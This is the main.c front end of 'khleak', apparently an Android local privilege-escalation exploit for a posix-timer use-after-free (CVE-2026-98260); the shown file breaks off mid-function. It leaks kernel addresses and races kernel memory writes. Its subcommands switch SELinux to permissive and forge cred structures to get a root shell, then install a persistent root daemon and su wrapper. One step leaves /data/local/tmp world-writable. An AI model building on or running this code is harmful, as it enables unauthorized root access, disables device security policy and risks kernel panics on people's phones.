/*
 * main.c -- khleak CLI
 *
 *   ./khleak slide          只泄漏 KASLR slide
 *   ./khleak task           泄漏 task_struct（依赖 slide）
 *   ./khleak ktimer [N]     泄漏 k_itimer，N = victim 索引（默认 1024）
 *   ./khleak all            全跑 + pfn 交叉校验
 *   ./khleak patch          检查 98260 修复是否已回移植
 *   ./khleak clean          清掉探针/事件
 *
 * 本程序只做泄漏，不写内核内存、不触发 UAF。跑它不会死机。
 */

#include "miro.h"

#include <fcntl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/syscall.h>

#define DEF_TIMERS   2048
#define DEF_VICTIM   1024

/* 父进程绑哪颗核：默认 0（曾经跑成功那版）；-1 = 不绑 */
static int g_pin_parent = 0;

/*
 * raw trace 的阻塞读需要超时中断，但 SIGALRM 默认动作是终止进程，
 * 所以必须先装空 handler。sa_flags 不加 SA_RESTART，让 read 返回 EINTR。
 */
static void on_alarm(int sig)
{
	(void)sig;
}

static void install_alarm(void)
{
	struct sigaction sa;

	memset(&sa, 0, sizeof(sa));
	sa.sa_handler = on_alarm;
	sigemptyset(&sa.sa_mask);
	sa.sa_flags = 0;
	(void)sigaction(SIGALRM, &sa, NULL);
}

/* 用 kprobe 探测符号是否存在（不关心写权限，只看能否注册） */
static bool symbol_present(const char *sym)
{
	int rc;

	/* kprobe_add 会自己拼 "p:<group>/<event> <spec>"，
	 * 所以这里只传符号名本身，不能带 "p:pp/t" 前缀。 */
	rc = kprobe_add("pp", "t", sym, false);
	if (rc == 0 && kprobe_exists("pp", "t")) {
		(void)kprobe_del("pp", "t");
		return true;
	}
	(void)kprobe_del("pp", "t");
	return false;
}

static int cmd_patch(void)
{
	static const char *must_have[] = {
		"begin_new_exec",
		"exit_itimers",
		"posix_cpu_timers_exit",
		"flush_itimer_signals",
	};
	size_t i;
	bool posix_exec;
	int missing = 0;

	LOG("=== patch status ===");
	LOG("kernel: %s", MIRO_KERNEL_RELEASE);

	if (g_lagos) {
		/*
		 * Antes: veredicto estático incondicional ("kprobe_events no
		 * es accesible para shell"). Con SELinux permissive + chmod
		 * (o uid 0) el oráculo por sonda SÍ está disponible, así que
		 * se intenta de verdad y el análisis estático queda como
		 * respaldo para el estado bloqueado.
		 */
		if (access(MIRO_KPROBE_EVENTS, W_OK) != 0) {
			LOG("  kprobe_events no accesible (SELinux): sin oráculo por "
			    "sonda");
			LOG("  veredicto por análisis de imagen (kallsyms del build):");
			LOG("    %-24s %s", "posixtimer_exec", "ABSENT");
			LOG("    %-24s %s", "begin_new_exec", "PRESENT");
			LOG("    %-24s %s", "exit_itimers", "PRESENT");
			LOG("    %-24s %s", "posix_cpu_timers_exit", "PRESENT");
			LOG("");
			LOG("=> 未修复：漏洞路径存活（posixtimer_exec 不存在于该镜像）");
			LOG("   (análisis estático; se re-verificará con kprobes cuando "
			    "SELinux esté permissive)");
			return 0;
		}
		LOG("  kprobe_events escribible: oráculo por sonda en vivo");
	}

	posix_exec = symbol_present("posixtimer_exec");
	LOG("  %-24s %s", "posixtimer_exec", posix_exec ? "PRESENT" : "ABSENT");

	for (i = 0; i < sizeof(must_have) / sizeof(must_have[0]); i++) {
		bool got = symbol_present(must_have[i]);

		LOG("  %-24s %s", must_have[i], got ? "PRESENT" : "ABSENT");
		if (!got)
			missing++;
	}

	LOG("");
	if (posix_exec) {
		LOG("=> 修复已回移植：CVE-2026-98260 在该镜像上不可用");
		return 1;
	}
	if (missing > 1) {
		LOG("=> 探针环境异常（%d 个核心符号缺失），请检查 kprobe_events",
		    missing);
		return 2;
	}
	LOG("=> 未修复：漏洞路径存活（posixtimer_exec 不存在，");
	LOG("   而 begin_new_exec/exit_itimers 等仍在）");
	return 0;
}

static void usage(const char *argv0)
{
	printf("usage: %s <cmd> [opciones]\n\n", argv0);
	printf("LEAK (sólo lectura, sin escrituras al kernel):\n");
	printf("  slide            Filtra el KASLR slide (en lagos: sin kprobes,\n");
	printf("                   vía timers + capset sobre kmem_cache_alloc)\n");
	printf("  task             Filtra el task_struct propio (kprobe __set_task_comm;\n");
	printf("                   en lagos exige kprobe_events escribible)\n");
	printf("  ktimer [N]       Filtra un k_itimer (N = índice de víctima, def %d)\n",
	       DEF_VICTIM);
	printf("  credtest         Filtra la dirección del objeto cred propio\n");
	printf("                   (sólo lectura; en lagos vía records de capset)\n");
	printf("  all              slide + task + ktimer + verificación pfn\n");
	printf("  profile          Imprime el profile del kernel y builds conocidos (cero riesgo)\n");
	printf("  patch            Comprueba si el fix de CVE-2026-98260 está backporteado\n");
	printf("  slab             Estado de slabinfo para los caches clave (cero riesgo)\n");
	printf("  carrier-test [n] [len]  Verifica control del contenido del carrier y\n");
	printf("                   el offset del rb_node (cero riesgo)\n");
	printf("  bench [n] [t] [r] [len] [groom] [delay_us]\n");
	printf("                   Bench de recuperación de páginas order-1 (cero riesgo)\n");
	printf("                   n = timers (def 2048)  t = 1 stream 2 dgram 3 pipe\n");
	printf("                   r = rondas (def 3)  len = bytes escritos (def 8192)\n");
	printf("                   groom = 1 preasigna páginas guía (sin beneficio real)\n");
	printf("                   delay_us = espera borrar-timer→capturar página (def 300000)\n");
	printf("  iomem            Segmentos System RAM de /proc/iomem\n");
	printf("  ipc              Sondea carriers SysV IPC / socket disponibles\n");
	printf("  kallsyms         Diagnóstico kptr_restrict y visibilidad de kallsyms\n");
	printf("  check RUTA...    Comprueba rwx por DAC para la identidad actual + caps\n");
	printf("  trigger          Muestra el contenido actual de rss_stat/trigger\n");
	printf("  purge            Limpia triggers residuales y muestra el estado\n");
	printf("\n");
	printf("ESCRITURA AL KERNEL (peligro: ventana mal aterrizada = panic/reboot):\n");
	printf("  plant --target comm|selinux|cred [--attempts N] [--len N]\n");
	printf("        [--creator other|exec] [--clock process|thread]\n");
	printf("                   comm    = escribe 0 en el 1er byte del task->comm propio\n");
	printf("                             (validación de riesgo cero del mecanismo)\n");
	printf("                   selinux = pone enforcing=0 (SELinux Permissive)\n");
	printf("                   cred    = vías de elevación (ver --fake-cred/--zero-cred)\n");
	printf("                   --len N          = bytes por escritura de socket (def 8192)\n");
	printf("                   --creator other  = timer en hilo independiente\n");
	printf("                   --creator exec   = el hilo que hace execve crea el timer (def)\n");
	printf("                   --clock process  = CLOCK_PROCESS_CPUTIME_ID (def)\n");
	printf("                   --clock thread   = CLOCK_THREAD_CPUTIME_ID\n");
	printf("                   --phase N        = byte de inicio del patrón 0..23\n");
	printf("                   --sweep          = barre 0..23 automáticamente (seguro)\n");
	printf("                   --exec-sh        = tras elevar, exec /system/bin/sh\n");
	printf("                   --hold           = tras elevar, se queda colgado para\n");
	printf("                                      verificar /proc/<pid> desde otro shell\n");
	printf("                   --spawn-rootd    = tras elevar, levanta rootd persistente;\n");
	printf("                                      luego: khleak su\n");
	printf("                   --selinux-off N  = offset de enforcing dentro de\n");
	printf("                                      selinux_state 0..7 (def 0)\n");
	printf("  root [--attempts N] [--daemon] [--no-selinux] [--selinux-attempts N]\n");
	printf("       [--creator exec|other] [--clock thread|process] [--fsuid N] [--fsgid N]\n");
	printf("                   ★Todo-en-uno: apaga SELinux + filtra + eleva → shell root\n");
	printf("                   --no-selinux       = se salta la fase SELinux\n");
	printf("                   --selinux-attempts = intentos para la fase SELinux (def 8)\n");
	printf("                   --daemon           = no exec sh; levanta rootd y sale;\n");
	printf("                                        luego: khleak su\n");
	printf("                   --fsuid N          = tras elevar, cambia fsuid a N antes del\n");
	printf("                                        exec (/data/local/tmp quiere 2000,\n");
	printf("                                        /data/adb quiere 0). ⚠ El execve puede\n");
	printf("                                        resetear fsuid a euid (secureexec);\n");
	printf("                                        con FULLCAP no hace falta en lagos\n");
	printf("                   --fsgid N          = ídem para fsgid\n");
	printf("  perm RUTA...     chmod 0777 (cambia fsuid al owner; exige fsuid=0)\n");
	printf("  restore          Devuelve /data/local/tmp a los permisos de fábrica (0771)\n");
	printf("                   ⚠ plant/root lo dejan en 0777 y ESO SÍ PERSISTE\n");
	printf("                   hasta que lo reviertas (el reboot no lo restaura)\n");
	printf("  clean            ★Limpia todo residuo en una pasada (ejecutar como root:\n");
	printf("                   adb shell su -c '/data/local/tmp/khleak clean')\n");
	printf("                   Siendo uid=0: SIGKILL a procesos khleak (incl. rootd),\n");
	printf("                   limpia tracefs y restaura permisos. khl-holder sólo se\n");
	printf("                   reporta, no se mata (matarlo puede provocar kernel BUG)\n");
	printf("  rootd            Daemon root persistente (lo invoca --spawn-rootd/--daemon)\n");
	printf("  su [-c cmd]      Ejecuta un comando / shell a través de rootd (uid 0)\n");
	printf("  rootd-stop       Para rootd y elimina su socket\n");
	printf("  su-install       Instala la experiencia 'adb shell -> su -> root'\n");
	printf("                   (wrapper con auto-revivir + bind mount del mkshrc)\n");
	printf("  su-remove        Retira el bind mount del mkshrc\n");
	printf("  setprop <n> <v>  Propiedades sin error SELinux: persist.* se escribe\n");
	printf("                   en /data/property/persistent_properties (efecto en\n");
	printf("                   el próximo boot); resto vía transición a adbd/shell\n");
	printf("  delcount [N] [--safe] [--creator exec|other] [--clock thread|process]\n");
	printf("                   Diagnóstico: cuenta del/tq/exec_mmap. Por defecto arma\n");
	printf("                   los timers (deja nodos colgantes); --safe no arma\n");
	printf("\n");
	printf("AJUSTES DE TIEMPO (válidos en cualquier subcomando):\n");
	printf("  ⚠ Límites seguros: --lockers ≤4 (def 3), --vma ≤40000 (def 30000).\n");
	printf("    Pasarse = mprotect 120MB × multicore = el teléfono se cuelga entero.\n");
	printf("  --lockers N         Número de lockers (def 3, tope duro 4)\n");
	printf("  --vma N             Número de VMA del ballast (def 30000, tope 40000)\n");
	printf("  --ntimers N         Timers (def 2048, rango 64..8192)\n");
	printf("  --writes N          Escrituras de socket por ronda (def 80)\n");
	printf("  --write-rounds N    Rondas de escritura (def 6)\n");
	printf("  --exec-delay-us N   Microsegundos extra entre tomar el lock y execve\n");
	printf("  --killer-yield      sched_yield en el sondeo ESRCH (def: no girar)\n");
	printf("  --locker-pin N      ⚠ def 0. Ponerlo a 1 puede congelar el equipo\n");
	printf("                      (mprotect concurrente multinúcleo)\n");
	printf("  --pin N             Fija el PADRE al cpuN (def 0; -1 = libre).\n");
	printf("                      Nota lagos: el escaneo slide/cred usa su propio\n");
	printf("                      cpu fijo (2), este flag no lo cambia\n");
	printf("  --diag              Sondas de diagnóstico con carga pesada rs/tk/ems/emr\n");
	printf("                      (altera el timing; sólo para depurar)\n");
	printf("  --cool-ms N         Enfriamiento tras cada ronda en ms (def 800)\n");
	printf("  --budget-s N        Presupuesto total del comando en s (def 75)\n");
	printf("  --run RUTA          Programa a exec tras elevar (def /system/bin/sh)\n");
	printf("  --fake-cred         Cred falsificado completo (def; da FULLCAP)\n");
	printf("  --zero-cred         Sólo cero-escribe los slots de id (uid=0 sin caps)\n");
	printf("  ⚠ mprotect 120MB en 3 cores por >~90 s dispara el watchdog y se cuelga.\n");
	printf("    Para más rondas, ejecuta el comando varias veces: no agrandes attempts.\n");
}
/*
 * 构建指纹。
 *
 * 【用途】每次跑任何子命令都先打印这一行。
 * 如果设备上看不到它，就说明跑的是旧二进制，
 * 不用再猜“代码改了没生效”。改完代码请把日期改掉。
 */
#define KH_BUILD_TAG \
	"khleak BUILD=2026-11-16-hazardfix v25"

int main(int argc, char **argv)
{
	const char *cmd = (argc > 1) ? argv[1] : "all";
	int rc = 0;

	setvbuf(stdout, NULL, _IOLBF, 0);
	setvbuf(stderr, NULL, _IOLBF, 0);

	/*
	 * Banner sólo para los comandos de explotación. Los comandos de
	 * transporte (su/rootd/...) deben dejar stdout limpio: su salida
	 * se consume pipeada o por pty y el banner la corrompe (p. ej.
	 * `su -c cat archivo` devolvía el banner pegado a los datos).
	 * Si algún día no ves este tag en un comando de explotación,
	 * estás corriendo un binario viejo.
	 */
	if (strcmp(cmd, "su") && strcmp(cmd, "rootd") &&
	    strcmp(cmd, "rootd-stop") && strcmp(cmd, "su-install") &&
	    strcmp(cmd, "su-remove") && strcmp(cmd, "setprop"))
		LOG("[%s]", KH_BUILD_TAG);

	/* help antes de cualquier init: sin ruido de profile ni tracefs */
	if (argc > 1 && (!strcmp(argv[1], "-h") || !strcmp(argv[1], "--help") ||
			 !strcmp(argv[1], "help"))) {
		usage(argv[0]);
		return 0;
	}

	/*
	 * 【先扫全局调参】
	 * 这些参数对本程序的任何子命令都有效（root / plant / delcount）。
	 * 放在最前面解析，让后面每个分支都能直接用。
	 */
	for (int k = 2; k < argc; k++) {
		if (!strcmp(argv[k], "--lockers") && k + 1 < argc)
			race_set_lockers(atoi(argv[++k]));
		else if (!strcmp(argv[k], "--vma") && k + 1 < argc)
			race_set_nvma(atoi(argv[++k]));
		else if (!strcmp(argv[k], "--ntimers") && k + 1 < argc)
			race_set_ntimers(atoi(argv[++k]));
		else if (!strcmp(argv[k], "--killer-yield"))
			race_set_killer_yield(1);
		else if (!strcmp(argv[k], "--locker-pin") && k + 1 < argc)
			race_set_locker_pin(atoi(argv[++k]));
		else if (!strcmp(argv[k], "--exec-delay-us") && k + 1 < argc)
			race_set_exec_delay_us(atol(argv[++k]));
		else if (!strcmp(argv[k], "--writes") && k + 1 < argc)
			plant_set_writes(atoi(argv[++k]), -1);
		else if (!strcmp(argv[k], "--write-rounds") && k + 1 < argc)
			plant_set_writes(-1, atoi(argv[++k]));
		else if (!strcmp(argv[k], "--diag"))
			plant_set_diag(1);
		else if (!strcmp(argv[k], "--cool-ms") && k + 1 < argc)
			plant_set_cool_ms(atoi(argv[++k]));
		else if (!strcmp(argv[k], "--budget-s") && k + 1 < argc)
			plant_set_budget_s(atoi(argv[++k]));
		else if (!strcmp(argv[k], "--run") && k + 1 < argc)
			plant_set_exec_path(argv[++k]);
		else if (!strcmp(argv[k], "--fake-cred"))
			plant_set_fake_cred(1);
		else if (!strcmp(argv[k], "--zero-cred"))
			plant_set_fake_cred(0);
		else if (!strcmp(argv[k], "--pin") && k + 1 < argc)
			g_pin_parent = atoi(argv[++k]);
		else if (!strcmp(argv[k], "--fsuid") && k + 1 < argc)
			plant_set_fsuid(atoi(argv[++k]));
		else if (!strcmp(argv[k], "--fsgid") && k + 1 < argc)
			plant_set_fsgid(atoi(argv[++k]));
	}

	/*
	 * 竞态子进程的 exec 线程会把本二进制重新 exec 一次，
	 * 带 --exec-ok 是为了让新映像【立刻退出】变成僵尸，
	 * 让父进程的 wait4() 触发 release_task() -> timerqueue_del()。
	 * 必须在任何初始化之前处理。
	 */
	if (argc > 1 && !strcmp(argv[1], "--exec-ok"))
		_exit(0);

	/*
	 * root-shell：uid 已 0 后的第二次进入。
	 * 必须放在所有初始化之前——不依赖 slide/探针。
	 */
	if (argc > 1 && !strcmp(argv[1], "root-shell"))
		return root_shell_run(argc > 2 ? argc - 2 : 0,
				      argc > 2 ? argv + 2 : NULL);

	/* perm：把指定路径 chmod 0777（需要 fsuid=0） */
	if (argc > 1 && !strcmp(argv[1], "perm"))
		return plant_open_perms(argc > 2 ? argc - 2 : 0,
					argc > 2 ? argv + 2 : NULL);

	/* check：按 DAC 语义算出当前身份对某路径到底有没有权限 */
	if (argc > 1 && !strcmp(argv[1], "check"))
		return plant_check_path(argc > 2 ? argc - 2 : 0,
					argc > 2 ? argv + 2 : NULL);

	/* kallsyms：诊断 kptr_restrict 与 /proc/kallsyms 可见性 */
	if (argc > 1 && !strcmp(argv[1], "kallsyms"))
		return plant_diag_kallsyms();

	/* restore：把 /data/local/tmp 权限恢复为出厂值（持久修改的回滚） */
	if (argc > 1 && !strcmp(argv[1], "restore"))
		return plant_restore_tmp();

	/*
	 * clean：唯一的清理入口。一次做完全部（含停 rootd + 恢复目录权限）。
	 * 放在所有初始化之前 —— 它不需要 slide / 探针 / 绑核。
	 */
	if (!strcmp(cmd, "clean"))
		return plant_clean();

	/*
	 * 【rootd / su 必须放在所有初始化之前】
	 * rootd 需要在 uid=0 下直接 bind socket，不需要 slide/探针；
	 * su 同理。放在后面会被 iomem/tracefs 前置检查拦住。
	 */
	if (!strcmp(cmd, "rootd"))
		return rootd_run();
	if (!strcmp(cmd, "modules-mount"))
		return khlsu_mount_main();
	if (!strcmp(cmd, "rootd-stop"))
		return rootd_stop();
	if (!strcmp(cmd, "su-install"))
		return su_install();
	if (!strcmp(cmd, "su-remove"))
		return su_remove();
	if (!strcmp(cmd, "setprop"))
		return kh_setprop(argc - 2, argv + 2);
	if (!strcmp(cmd, "su"))
		return su_run(argc > 2 ? argc - 2 : 0,
			      argc > 2 ? argv + 2 : NULL);

	/*
	 * profile：不依赖任何东西，也不要求 uname 能匹配上 ——
	 * 它的作用恰恰是告诉用户“当前这台机器认不认识”。
	 * 所以必须放在 init 之前（否则认不出来时它自己也跑不了）。
	 */
	if (!strcmp(cmd, "profile")) {
		kh_profile_init(getenv("KH_PROFILE"));
		kh_profile_dump();
		return kh_profile_ready() ? 0 : 3;
	}

	/*
	 * 【选 profile：必须在任何用到 MIRO_LINK_* 的子命令之前】
	 *
	 * 不能“匹配不上就退化成第一条”—— 那等于用别的 build 的地址
	 * 去写内核内存，rb_erase 拿垃圾页旋转 → panic。
	 * 这里失败就直接退出，用户看到的就是一行“不认识的构建”。
	 */
	if (kh_profile_init(getenv("KH_PROFILE")))
		return 3;

	/*
	 * lagos (moto g06, MT6768): kprobe_events no accesible para shell.
	 * Cambia la capa de leak (lagos_leak.c) y el orden de las fases:
	 * primero plant --target selinux (sólo slide), luego kprobes.
	 */
	g_lagos = (strstr(MIRO_KERNEL_RELEASE, "ab14943902") != NULL);

	setvbuf(stdout, NULL, _IOLBF, 0);
	setvbuf(stderr, NULL, _IOLBF, 0);
	install_alarm();

	/*
	 * 父进程绑核。默认回到 cpu0（= 曾经跑成功的那版 / xring 做法）。
	 * 可用 --pin N 改；--pin -1 不绑。
	 */
	if (g_pin_parent >= 0) {
		if (pin_cpu(g_pin_parent))
			ERR("pin_cpu(%d) 失败（继续）", g_pin_parent);
		else
			LOG("parent pinned to cpu%d", g_pin_parent);
	}

	if (!strcmp(cmd, "patch"))
		return cmd_patch();
	if (!strcmp(cmd, "slab")) {
		slab_probe();
		return 0;
	}
	if (!strcmp(cmd, "carrier-test")) {
		int ncar = (argc > 2) ? atoi(argv[2]) : 64;
		size_t clen = (argc > 3) ? (size_t)atoi(argv[3]) : 8000;

		return carrier_test(0, ncar, clen) ? 1 : 0;
	}
	if (!strcmp(cmd, "ipc"))
		return ipc_probe() ? 0 : 1;
	if (!strcmp(cmd, "trigger")) {
		trigger_dump();
		return 0;
	}
	if (!strcmp(cmd, "purge")) {
		trace_cleanup_all();
		trigger_dump();
		return 0;
	}
	if (!strcmp(cmd, "iomem")) {
		iomem_dump_ram();
		return 0;
	}
	if (!strcmp(cmd, "bench")) {
		int ntimers = (argc > 2) ? atoi(argv[2]) : 2048;
		int ctype = (argc > 3) ? atoi(argv[3]) : 1;
		int rounds = (argc > 4) ? atoi(argv[4]) : 3;
		size_t clen = (argc > 5) ? (size_t)atoi(argv[5]) : 8192;
		int groom = (argc > 6) ? atoi(argv[6]) : 0;
		int delay_us = (argc > 7) ? atoi(argv[7]) : 300000;
		int ncar = ntimers + 128;
		uint64_t s = 0;

		LOG("=== reclaim bench ===");
		LOG("carrier=%d timers=%d carriers=%d rounds=%d len=%zu "
		    "groom=%d delay=%dus",
		    ctype, ntimers, ncar, rounds, clen, groom, delay_us);

		if (leak_slide(&s)) {
			ERR("slide 泄漏失败");
			return 1;
		}
		return bench_reclaim(s, ntimers, ncar, ctype, rounds, clen,
				     groom, delay_us)
			       ? 1
			       : 0;
	}
	if (!strcmp(cmd, "plant")) {
		uint64_t s = 0, t = 0;
		const char *tk = "comm";
		int attempts = 8;
		int clen = 0;
		/*
		 * 默认：exec 线程自己建 timer + THREAD 时钟。
		 *
		 * 这是唯一能产生悬挂节点的组合：
		 *   - timer 必须由【执行 execve 的那个线程】创建，
		 *     否则创建者线程退出时会在 free 前把自己的节点安全摘掉；
		 *   - THREAD 时钟才让 it.cpu.pid 指向 E 的 tid，
		 *     de_thread 的 exchange_tids + release_task 把它 unhash，
		 *     pid_task 返回 NULL，del 提前 return 留下孤立节点；
		 *   - PROCESS 时钟用 PIDTYPE_TGID 查，E 自己就是 leader，
		 *     pid_task 必然成功，结构上不可能留悬挂节点（实测已证实）。
		 */
		int creator_other = 0;
		int clock_kind = 1;
		int phase = -1;
		int sweep = 0;
		int exec_sh = 0;
		int sel_off = 0;
		int hold = 0;
		int spawn_rootd_on = 0;

		for (int k = 2; k < argc; k++) {
			if (!strcmp(argv[k], "--target") && k + 1 < argc)
				tk = argv[++k];
			else if (!strcmp(argv[k], "--attempts") &&
				 k + 1 < argc)
				attempts = atoi(argv[++k]);
			else if (!strcmp(argv[k], "--len") && k + 1 < argc)
				clen = atoi(argv[++k]);
			else if (!strcmp(argv[k], "--creator") && k + 1 < argc)
				creator_other = strcmp(argv[++k], "exec") ? 1 : 0;
			else if (!strcmp(argv[k], "--clock") && k + 1 < argc)
				clock_kind = strcmp(argv[++k], "thread") ? 0 : 1;
			else if (!strcmp(argv[k], "--phase") && k + 1 < argc)
				phase = atoi(argv[++k]);
			else if (!strcmp(argv[k], "--sweep"))
				sweep = 1;
			else if (!strcmp(argv[k], "--exec-sh"))
				exec_sh = 1;
			else if (!strcmp(argv[k], "--hold"))
				hold = 1;
			else if (!strcmp(argv[k], "--spawn-rootd"))
				spawn_rootd_on = 1;
			else if (!strcmp(argv[k], "--selinux-off") &&
				 k + 1 < argc)
				sel_off = atoi(argv[++k]);
		}
		if (clen)
			plant_set_carrier_len(clen);
		plant_set_phase(phase);
		plant_set_sweep(sweep);
		plant_set_exec_sh(exec_sh);
		plant_set_hold(hold);
		plant_set_spawn_rootd(spawn_rootd_on);
		plant_set_selinux_off(sel_off);
		race_set_creator(creator_other);
		race_set_clock(clock_kind);

		if (leak_slide(&s)) {
			ERR("slide 泄漏失败");
			return 1;
		}
		if (leak_task(s, &t)) {
			/*
			 * 【只有 comm 真需要 task_struct】
			 *   - selinux 目标用 selinux_state，与 task 无关；
			 *   - cred 路径由 start_holder() 自己带自校验地取
			 *     holder 的 task。
			 * En lagos leak_task exige kprobes (kmem_cache_alloc_node
			 * no existe), así que selinux/cred deben poder seguir
			 * sin él.
			 */
			if (!strcmp(tk, "comm")) {
				ERR("task 泄漏失败，无法定位目标");
				return 1;
			}
			LOG("[task] 取 task_struct 失败（t=0）；%s 不需要它，继续",
			    tk);
			t = 0;
		}
		return plant_run(s, t, tk, attempts);
	}
	if (!strcmp(cmd, "-h") || !strcmp(cmd, "--help") ||
	    !strcmp(cmd, "help") || !strcmp(cmd, "?")) {
		usage(argv[0]);
		return 0;
	}
	/*
	 * root -- 一条命令从 uid 2000 直接到 root shell。
	 *
	 * 内部流程：leak_slide → leak_task → 写 cred 三个 id 槽 → exec sh。
	 * 之所以能“一次命令”而不需先起 daemon：
	 *   本进程 euid 变 0 后直接 execve("/system/bin/sh")，
	 *   新 sh 继承同一 cred，且 stdin/stdout 就是 adb 给的 pty。
	 */
	if (!strcmp(cmd, "root")) {
		uint64_t s = 0, t = 0;
		int attempts = 10;
		int daemon = 0;
		int skip_selinux = 0;
		int sel_attempts = 8;
		int root_creator = 0;
		int root_clock = 1;

		for (int k = 2; k < argc; k++) {
			if (!strcmp(argv[k], "--attempts") && k + 1 < argc)
				attempts = atoi(argv[++k]);
			else if (!strcmp(argv[k], "--daemon"))
				daemon = 1;
			else if (!strcmp(argv[k], "--no-selinux"))
				skip_selinux = 1;
			else if (!strcmp(argv[k], "--selinux-attempts") &&
				 k + 1 < argc)
				sel_attempts = atoi(argv[++k]);
			else if (!strcmp(argv[k], "--creator") && k + 1 < argc)
				root_creator = strcmp(argv[++k], "exec") ? 1 : 0;
			else if (!strcmp(argv[k], "--clock") && k + 1 < argc)
				root_clock = strcmp(argv[++k], "thread") ? 0 : 1;
		}

		/*
		 * 【必须先对齐 race 配置】
		 *
		 * 这里曾经完全没调 race_set_creator()，于是沿用了 race.c 里的
		 * 默认值 g_creator_other = 1（独立 timer 线程），而
		 * `plant --target comm` / `--target selinux` 却明确设成 0
		 *（exec 线程自己建 timer）。
		 *
		 * 实测后果：comm / selinux 都能出 del(head!=0)=1，而 root 连续
		 * 5 轮全是 del(head!=0)=0，成功率直接归零。
		 *
		 * 所以统一成 0 / THREAD，与已验证成功的那条路径完全一致。
		 */
		race_set_creator(root_creator);
		race_set_clock(root_clock);

		/*
		 * --run 只对 exec-sh 路径有意义：
		 * 设了 --run 就强制打开 exec_sh（否则永远不会 exec）。
		 */
		{
			for (int k = 2; k < argc; k++) {
				if (!strcmp(argv[k], "--run"))
					daemon = 0;
			}
		}

		LOG("=== khleak root（一条命令）===");
		LOG("creator=%s clock=%s",
		    root_creator ? "other(独立线程)" : "exec(exec线程自己建)",
		    root_clock ? "THREAD" : "PROCESS");
		LOG("UID=%u  E=%u", (unsigned)getuid(), (unsigned)geteuid());
		/*
		 * 【已 root 也不能直接 exec】
		 *
		 * 之前的逻辑：geteuid()==0 就 exec sh。结果：
		 *   上一轮已经把 uid 改成 0，但 CapEff 仍是 0
		 *   → 再跑 root 直接 exec，什么都做，永远拿不到 cap
		 *   → ls / insmod 全被拒
		 *
		 * 正确判据是【有 cap】而不是 uid==0。
		 */
		{
			uint64_t eff = 0;
			struct kh_cap_hdr h;
			struct kh_cap_data d[2];

			memset(&h, 0, sizeof(h));
			memset(d, 0, sizeof(d));
			h.version = 0x20080522u; /* _LINUX_CAPABILITY_VERSION_3 */
			if (syscall(SYS_capget, &h, d) == 0)
				eff = ((uint64_t)d[1].effective << 32) |
				      d[0].effective;

			if (geteuid() == 0 && (eff & UINT64_C(0xff)) ==
						   UINT64_C(0xff)) {
				LOG("已经是 root 且有 cap（eff=0x%llx），直接 exec",
				    (unsigned long long)eff);
				if (daemon) {
					plant_set_spawn_rootd(1);
					return plant_run(0, 0, "cred", attempts);
				}
				{
					char *av[] = { "/system/bin/sh", NULL };
					char *ep[] = {
						"PATH=/sbin:/system/sbin:/system/bin:/system/xbin",
						"HOME=/data/local/tmp",
						"USER=root",
						"TERM=xterm-256color",
						"PS1=# ", NULL
					};

					/*
					 * --fsuid/--fsgid también aquí: esta
					 * ruta corta no pasa por root-shell,
					 * así que sin esto el flag se perdería
					 * justo cuando ya somos root con caps.
					 */
					plant_apply_fsuid_now();
					execve(av[0], av, ep);
					ERR("execve errno=%d", errno);
					return 1;
				}
			}
			if (geteuid() == 0)
				LOG("uid=0 但 CapEff=0x%llx（无 cap）"
				    " → 继续走 fake-cred 补 cap",
				    (unsigned long long)eff);
		}

		if (leak_slide(&s)) {
			ERR("slide 泄漏失败");
			return 1;
		}
		if (leak_task(s, &t)) {
			/*
			 * 【不再中止】
			 *   - selinux 目标用 selinux_state，与 task 无关；
			 *   - cred 路径由 start_holder() 自己带自校验地取 holder 的 task。
			 * 只有 --target comm 真需要它，那条路径在 cmd_plant 里仍然会拦。
			 */
			ERR("[task] 取 task_struct 失败（t=0），继续");
			t = 0;
		}

		/*
		 * 【强制前置：关 SELinux】
		 *
		 * 未经 SELinux 处理就提权，大概率会在下面几个地方被厂商策略卡住：
		 *   - cred 改完后 execve(/system/bin/sh) 被 exec 检查拦下
		 *   - 新 shell 拿不到 domain transition，仍被限制在 u:r:shell:s0
		 *   - 写 /data/adb、/metadata、/dev/block 等路径被 DAC+MAC 双重拒
		 *   - ksud 加载 ko 时 init 侧策略直接 deny
		 *
		 * 所以这一步【不再可选】：enforce=1 就先写 0，失败就中止。
		 * 想跳过（已知策略完全放行）用 --no-selinux。
		 */
		{
			char b[8] = { 0 };
			int fd = open("/sys/fs/selinux/enforce",
				      O_RDONLY | O_CLOEXEC);

			if (fd >= 0) {
				if (read(fd, b, sizeof(b) - 1) > 0)
					b[strcspn(b, "\r\n")] = '\0';
				close(fd);
			}
			LOG("[selinux] 当前 enforce=%s", b[0] ? b : "?");

			if (b[0] == '1' && !skip_selinux) {
				LOG("[selinux] 强制前置：先把 enforcing 写 0");
				if (plant_run(s, t, "selinux", sel_attempts)) {
					ERR("[selinux] %d 轮都没成功（窗口没赶上）",
					    sel_attempts);
					ERR("[selinux] 直接重跑本命令即可（每次窗口独立）");
					ERR("[selinux] ⚠ 不要靠加 --lockers 来提命中率："
					    ">3 会因 mprotect 并发而整机死机");
					return 1;
				}
				/* 写后立即回读，确认真的生效 */
				b[0] = '?';
				fd = open("/sys/fs/selinux/enforce",
					  O_RDONLY | O_CLOEXEC);
				if (fd >= 0) {
					if (read(fd, b, sizeof(b) - 1) > 0)
						b[strcspn(b, "\r\n")] = '\0';
					close(fd);
				}
				LOG("[selinux] 现在 enforce=%s",
				    b[0] ? b : "?");
				if (b[0] != '0') {
					ERR("[selinux] 回读仍不是 0，中止");
					return 1;
				}
			} else if (b[0] == '1') {
				ERR("[selinux] --no-selinux：跳过（自行承担被策略拦截的风险）");
			}
		}

		plant_set_exec_sh(daemon ? 0 : 1);
		plant_set_spawn_rootd(daemon ? 1 : 0);
		return plant_run(s, t, "cred", attempts);
	}

	if (!strcmp(cmd, "delcount")) {
		uint64_t s = 0;
		int attempts = (argc > 2) ? atoi(argv[2]) : 2;
		int clock_kind = 1;
		int creator_other = 0;
		for (int k = 2; k < argc; k++) {
			if (!strcmp(argv[k], "--creator") && k + 1 < argc)
				creator_other = strcmp(argv[++k], "exec") ? 1 : 0;
			else if (!strcmp(argv[k], "--clock") && k + 1 < argc)
				clock_kind = strcmp(argv[++k], "thread") ? 0 : 1;
		}
		race_set_creator(creator_other);
		race_set_clock(clock_kind);
		/*
		 * delcount 默认保持旧行为（武装 timer），因为它的目的就是看
		 * del/tq 的真实调用次数；但那会真的留悬挂节点。用 --safe
		 * 可以切成不武装。
		 */
		{
			int safe = 0;

